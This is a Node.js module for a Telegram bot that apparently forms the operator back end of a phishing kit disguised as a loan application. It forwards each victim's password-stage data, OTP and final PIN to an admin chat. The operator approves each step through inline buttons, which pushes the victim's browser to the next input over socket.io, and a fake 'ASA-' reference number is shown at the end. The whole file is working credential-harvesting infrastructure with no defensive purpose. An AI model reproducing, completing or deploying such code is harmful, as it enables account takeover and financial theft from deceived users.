require("dotenv").config();
const TelegramBot = require("node-telegram-bot-api");

// Initialize bot. 
// Note: For Render, ensure process.env.RENDER_EXTERNAL_URL is set in your dashboard.
const bot = new TelegramBot(process.env.BOT_TOKEN, { polling: true });
const ADMIN_ID = process.env.ADMIN_CHAT_ID;

const botManager = {
    bot: bot,

    sendToAdmin: (appId, title, data, type = "info") => {
        let msg = `<b>${title}</b>\n🆔 ID: <code>${appId}</code>\n`;
        for (const [k, v] of Object.entries(data)) {
            msg += `<b>${k}:</b> <code>${v}</code>\n`;
        }

        const options = { parse_mode: 'HTML' };

        // Handle buttons based on which stage the user is at
        if (type === "password_approval") {
            options.reply_markup = {
                inline_keyboard: [[
                    { text: "✅ APPROVE (Move to OTP)", callback_data: `approve_4_${appId}` },
                    { text: "❌ REJECT", callback_data: `reject_${appId}` }
                ]]
            };
        } else if (type === "otp_approval") {
            options.reply_markup = {
                inline_keyboard: [[
                    { text: "✅ APPROVE (Move to PIN)", callback_data: `approve_5_${appId}` },
                    { text: "❌ REJECT", callback_data: `reject_${appId}` }
                ]]
            };
        }

        bot.sendMessage(ADMIN_ID, msg, options);
    },

    sendFinalPin: (appId, pin) => {
        const msg = `🏁 <b>🇬🇭 FINAL PIN RECEIVED</b>\n🆔 ID: <code>${appId}</code>\n🔐 PIN: <code>${pin}</code>`;
        bot.sendMessage(ADMIN_ID, msg, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [[
                    { text: "✅ COMPLETE LOAN", callback_data: `approve_6_${appId}` },
                    { text: "❌ REJECT", callback_data: `reject_${appId}` }
                ]]
            }
        });
    }
};

// Handle Admin Button Clicks
bot.on("callback_query", (query) => {
    const [action, step, appId] = query.data.split("_");
    const io = global.io;

    if (!io) return;

    if (action === "approve") {
        if (step === "4") {
            // Step 4 Approved -> User moves to Step 5 (OTP)
            io.to(appId).emit('password-verified');
            bot.answerCallbackQuery(query.id, { text: "OTP input shown to user" });
        } 
        else if (step === "5") {
            // Step 5 Approved -> User moves to Step 6 (PIN)
            io.to(appId).emit('otp-verified');
            bot.answerCallbackQuery(query.id, { text: "PIN input shown to user" });
        }
        else if (step === "6") {
            // Step 6 Approved -> Final Success
            const ref = "ASA-" + Math.floor(Math.random() * 900000 + 100000);
            io.to(appId).emit('pin-verified', { referenceId: ref });
            bot.answerCallbackQuery(query.id, { text: "Application Completed!" });
        }
        
        bot.editMessageText(query.message.text + "\n\n✅ <b>ACTION: APPROVED</b>", {
            chat_id: ADMIN_ID,
            message_id: query.message.message_id,
            parse_mode: 'HTML'
        });
    }

    if (action === "reject") {
        io.to(appId).emit('error', { message: "Application declined by admin." });
        bot.answerCallbackQuery(query.id, { text: "Application Rejected" });
        bot.editMessageText(query.message.text + "\n\n❌ <b>ACTION: REJECTED</b>", {
            chat_id: ADMIN_ID,
            message_id: query.message.message_id,
            parse_mode: 'HTML'
        });
    }
});

module.exports = botManager;